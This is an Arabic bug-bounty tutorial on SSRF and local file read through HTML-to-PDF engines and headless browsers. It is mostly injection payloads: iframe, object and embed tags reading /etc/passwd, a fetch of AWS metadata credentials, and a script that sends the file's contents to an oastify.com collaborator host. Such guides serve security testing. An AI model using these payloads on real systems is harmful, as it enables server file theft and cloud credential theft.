> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/01-ssrf/README|📁 01-ssrf]]

---

# 📑 ثغرات SSRF وسرقة الملفات عبر مولدات الـ PDF والمتصفحات الخفية (Headless Chrome SSRF & LFI)

> **المرحلة**: 07.1 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $15,000

---

## 1. ما هي الثغرة؟ (Bug Definition & Concept)
تعتمد تطبيقات الويب الحديثة على تحويل صفحات HTML إلى ملفات PDF أو صور (لتوليد الفواتير، التذاكر، أو السيرة الذاتية).
- الأدوات المستخدمة في السيرفر: `wkhtmltopdf`, `Puppeteer`, `Headless Chrome / Chromium`, `WeasyPrint`, `TCPDF`.
- **المشكلة الخطيرة**: محرك الـ PDF يقوم بتشغيل محرك متصفح حقيقي في السيرفر لقراءة كود HTML وتصييره (Rendering).
- إذا كان التطبيق يسمح لك بكتابة نص يظهر داخل الفاتورة أو التقرير، فيمكنك حقن وسوم HTML مثل `<iframe>` أو وسوم جافاسكريبت `<script>` تُجبر المتصفح الخفي في السيرفر على قراءة الملفات الداخلية أو التحدث مع خدمات السحابة!

---

## 2. الاستطلاع وتحديد الأماكن المعرضة للثغرة (Recon & Discovery)
ابحث عن أي ميزة في الموقع تقدم لك تنزيلاً بصيغة PDF:
1. **الفواتير وإيصالات الشراء**: مسارات مثل `/orders/invoice/pdf`, `/download-receipt`.
2. **تصدير التقارير والسير الذاتية**: مسارات مثل `/export/pdf`, `/generate-cv`.
3. **أدوات تحويل الروابط إلى صور (URL to Screenshot / Website Preview)**.
4. **حقول الإدخال التي تنعكس داخل الـ PDF**: اسمك، عنوان الشحن، الملاحظات الإضافية في الطلب.

---

## 3. كيفية الاكتشاف والاستغلال خطوة بخطوة (Detection & Exploitation Flow)

### الخطوة 1: فحص إمكانية حقن HTML داخل الـ PDF
في خانة اسم المستخدم أو عنوان الفاتورة، اكتب:
```html
<h1>Test HTML Injection</h1><b style="color:red">Big Red</b>
```
اضغط "تحميل الفاتورة PDF". هل ظهر النص بحجم كبير وباللون الأحمر؟  
إذا نعم، فأنت تتحكم في كود الـ HTML الذي يعالجه محرك الـ PDF!

---

### الخطوة 2: قراءة الملفات المحلية عبر `<iframe>` (Local File Read - LFI)
احقن هذا الكود في خانة العنوان:
```html
<iframe src="file:///etc/passwd" width="800px" height="600px"></iframe>
```
أو على أنظمة ويندوز:
```html
<iframe src="file:///c:/windows/win.ini" width="800px" height="600px"></iframe>
```
حمّل ملف الـ PDF وافتحه: **ستجد محتويات ملف `/etc/passwd` مطبوعة ومصورة بالكامل داخل صفحة الـ PDF!**

---

### الخطوة 3: سرقة ميتاداتا السحابة AWS / GCP عبر الـ SSRF
احقن رابط الميتاداتا داخل الـ iframe:
```html
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="800px" height="400px"></iframe>
```
حمّل الـ PDF وانسخ مفاتيح الـ AWS السرية المطبوعة داخل الملف!

---

### الخطوة 4: استغلال JavaScript لقراءة الملفات عندما تفشل الـ iframes
إذا كان السيرفر يحظر وسم `<iframe>`، استخدم وسم `<script>` مع طلب AJAX متزامن:
```html
<script>
  x = new XMLHttpRequest();
  x.open('GET', 'file:///etc/passwd', false);
  x.send();
  document.write('<pre>' + x.responseText + '</pre>');
</script>
```
يقوم متصفح السيرفر الخفي بتشغيل الجافاسكريبت، جلب الملف، وكتابته داخل المستند قبل طباعته في الـ PDF!

---

## 4. ترسانة الحمولات وطرق التجاوز (Bypasses & Payloads)

### تجاوز فلاتر الكلمات المحظورة عبر تضمين وسوم بديلة:
```html
<!-- استخدام وسم object -->
<object data="file:///etc/passwd" width="600" height="400"></object>

<!-- استخدام وسم embed -->
<embed src="file:///etc/passwd" width="600" height="400">

<!-- سحب البيانات عبر بروتوكول HTTP وإرسالها لخادمك إذا كان الـ PDF لا يعرض الصور -->
<script>
  var req = new XMLHttpRequest();
  req.open('GET', 'file:///etc/passwd', false);
  req.send();
  var leak = new Image();
  leak.src = 'http://xyz.oastify.com/?data=' + btoa(req.responseText);
</script>
```
